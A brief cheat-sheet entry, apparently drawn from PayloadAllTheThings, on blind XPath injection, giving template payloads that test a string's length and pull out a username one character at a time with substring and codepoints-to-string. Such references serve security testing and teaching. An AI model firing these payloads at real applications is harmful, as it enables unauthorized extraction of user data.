# XPath Injection — Techniques

1 step-by-step write-ups.

## Blind Exploitation

**Target:** N/A (reference: PATT)

1. Size of a string

    ```sql
    and string-length(account)=SIZE_INT
    ```

2. Access a character with `substring`, and verify its value the `codepoints-to-string` function

    ```sql
    substring(//user[userid=5]/username,2,1)=CHAR_HERE
    substring(//user[userid=5]/username,2,1)=codepoints-to-string(INT_ORD_CHAR_HERE)
    ```
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings
